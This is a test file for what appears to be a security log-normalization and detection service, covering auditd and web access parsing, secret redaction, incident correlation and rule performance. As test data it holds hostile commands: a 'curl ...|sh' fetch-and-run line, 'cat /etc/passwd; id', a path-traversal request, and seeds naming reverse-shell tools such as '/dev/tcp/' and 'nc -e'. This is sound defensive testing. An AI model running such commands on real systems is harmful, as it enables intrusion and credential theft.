import time
import uuid
from datetime import UTC, datetime
from types import SimpleNamespace

import pytest

from app.correlation.engine import _norm_user
from app.detection import linux
from app.normalization.normalize import NormalizationError, prepare

HEAD = "node=web01 type={} msg=audit(1794736800.123:42):"
REAL = "\n".join([
    HEAD.format("SYSCALL") + ' arch=c000003e syscall=59 success=yes exit=0 a0=55d a1=55e a2=55f a3=8 items=2 ppid=900 pid=901 '
    'auid=4294967295 uid=33 gid=33 comm="sh" exe="/usr/bin/dash" key="exec"',
    HEAD.format("EXECVE") + ' argc=3 a0="sh" a1="-c" a2=' + b"cat /etc/passwd; id".hex().upper(),
    HEAD.format("CWD") + ' cwd="/var/www/html"',
    HEAD.format("PATH") + ' item=0 name="/bin/sh" inode=1 dev=08:01 mode=0100755',
    HEAD.format("PROCTITLE") + " proctitle=7368002D63",
])
ACCESS = 'shop.example:443 203.0.113.9 - bob [15/Nov/2026:17:00:00 +0700] "GET /a?f=../../etc/passwd HTTP/1.1" 404 12 "-" "x"'


def test_auditd_event_is_reassembled_and_decoded():
    ev, raw, _ = prepare("linux_auditd", REAL, 8192)
    assert (ev.host, ev.user, ev.process_name, ev.category) == ("web01", "www-data", "/usr/bin/dash", "process")
    assert ev.command_line == "sh -c cat /etc/passwd; id"
    assert ev.timestamp == datetime.fromtimestamp(1794736800.123, UTC)
    assert raw["record"]["cwd"] == "/var/www/html"


def test_auditd_enriched_names_chunked_arguments_and_redaction():
    secret = b"curl http://x/?token=abc123|sh".hex().upper()
    lines = [
        HEAD.format("SYSCALL") + ' syscall=59 uid=1001 exe="/usr/bin/bash"\x1dUID="deploy"',
        HEAD.format("EXECVE") + f' argc=3 a0="bash" a1="-c" a2_len={len(secret)} a2[0]={secret[:20]}',
        HEAD.format("EXECVE") + f" a2[1]={secret[20:]}",
    ]
    ev, raw, _ = prepare("linux_auditd", "\n".join(lines), 8192)
    assert ev.user == "deploy"
    assert ev.command_line == "bash -c curl http://x/?token=[REDACTED]|sh"
    assert "abc123" not in str(raw) and "616263313233" not in str(raw)


@pytest.mark.parametrize("payload", [
    "not auditd",
    REAL.replace("node=web01 ", ""),
    REAL.replace("node=web01 type=CWD", "node=db01 type=CWD"),
    REAL.replace("1794736800.123:42): cwd", "1794736800.123:43): cwd"),
    "\n".join(line for line in REAL.split("\n") if "EXECVE" not in line),
    REAL.replace("node=web01", "node=" + "a" * 256),
    REAL.replace("1794736800", "999999999999"),
])
def test_auditd_rejects(payload):
    with pytest.raises(NormalizationError):
        prepare("linux_auditd", payload, 8192)


def test_web_access_line():
    ev, raw, _ = prepare("web_access", ACCESS, 8192)
    assert (ev.host, ev.src_ip, ev.user, ev.action, ev.category) == ("shop.example", "203.0.113.9", "bob", "GET", "web")
    assert ev.command_line == "GET /a?f=../../etc/passwd" and raw["status"] == "404"
    assert ev.timestamp == datetime(2026, 11, 15, 10, 0, tzinfo=UTC)
    ev, raw, _ = prepare("web_access", ACCESS.replace("/a?f=", "/a?password=hunter2&f="), 8192)
    assert "hunter2" not in str(raw) + ev.command_line and "../../etc/passwd" in ev.command_line


@pytest.mark.parametrize("line", [
    ACCESS.split(" ", 1)[1],
    ACCESS.replace("203.0.113.9", "not-an-ip"),
    ACCESS.replace('"GET /a?f=../../etc/passwd HTTP/1.1"', '"-"'),
    ACCESS.replace("15/Nov/2026", "99/Nov/2026"),
])
def test_web_access_rejects(line):
    with pytest.raises(NormalizationError):
        prepare("web_access", line, 8192)


def test_api_ingest_links_web_request_and_shell_on_one_host(client):
    web = client.post("/api/v1/events", json={"source": "web_access", "payload": ACCESS.replace("shop.example:443", "web01")}).json()
    shell = client.post("/api/v1/events", json={"source": "linux_auditd", "payload": REAL}).json()
    assert [a["rule_id"] for a in web["alerts"]] == ["SX-018"]
    assert [a["rule_id"] for a in shell["alerts"]] == ["SX-019"]
    assert web["alerts"][0]["incident_id"] == shell["alerts"][0]["incident_id"]
    assert client.post("/api/v1/events", json={"source": "linux_auditd", "payload": REAL}).json()["duplicate"]


def test_service_and_numeric_accounts_never_link_hosts():
    assert [_norm_user(u) for u in ("www-data", "nginx", "1000", "4294967295", "deploy")] == [None, None, None, None, "deploy"]


class _NoRows:
    def scalars(self, _query):
        return []


SEEDS = [
    "../", "..", "%25", "%2e", "%c0%ae", ";a", "/", "=", "etc/", "> ", ">>", ">& ", "0<&1 ", "/dev/tcp/", "| ", "| sh ", "curl ",
    "$(", "<(", "bash <", "bash -c ", "sh -c ", "eval ", "; ", "& ", "( ", "-", "-c ", "sudo ", "sudo -u ", "chmod +x ", "x=1 ",
    "/etc/", ".ssh/", "a", " ", "history ", "rm ", "nc -e ", "python3 -c socket ", "cat < ", "--vacuum-time=",
    "/var/log/", "/etc/cron.d/", ".ssh/authorized_keys ", "crontab ", "mkfifo ",
]


def test_linux_and_web_rules_stay_fast_on_long_hostile_input():
    cfg = SimpleNamespace(bruteforce_window_seconds=300)
    checks = [linux.web_shell, linux.download_execute, linux.reverse_shell, linux.persistence, linux.log_tampering, linux.shadow_read]
    started = time.perf_counter()
    for seed in SEEDS:
        text = (seed * (16384 // len(seed) + 1))[:16384]
        for command, exe in ((f"sh -c {text}", "/usr/bin/dash"), (f"curl {text}", "/usr/bin/curl"), (f"nc {text}", "/usr/bin/nc")):
            ev = SimpleNamespace(id=uuid.uuid4(), source="linux_auditd", category="process", command_line=command, process_name=exe,
                                 user="www-data", host="h", timestamp=datetime.now(UTC))
            for check in checks:
                check(_NoRows(), ev, cfg)
        web = SimpleNamespace(id=uuid.uuid4(), source="web_access", command_line=f"GET /{text}", src_ip="203.0.113.9")
        linux.path_traversal(_NoRows(), web, cfg)
    assert time.perf_counter() - started < 8.0


@pytest.mark.parametrize("seed", ["a", "a=", '"', "\\", '\\"', " ", "[x] ", '] "', "a0=AB ", "msg=audit(", "password=", "token:", "1"])
def test_parsers_stay_fast_on_long_hostile_input(seed):
    text = (seed * (16384 // len(seed) + 1))[:16384]
    started = time.perf_counter()
    for source, payload in (
        ("linux_auditd", text), ("linux_auditd", HEAD.format("EXECVE") + " " + text), ("web_access", text),
        ("web_access", "h 203.0.113.9 - " + text), ("web_access", ACCESS.replace("../../", text)),
    ):
        try:
            prepare(source, payload[:16384], 8192)
        except NormalizationError:
            pass
    assert time.perf_counter() - started < 1.0
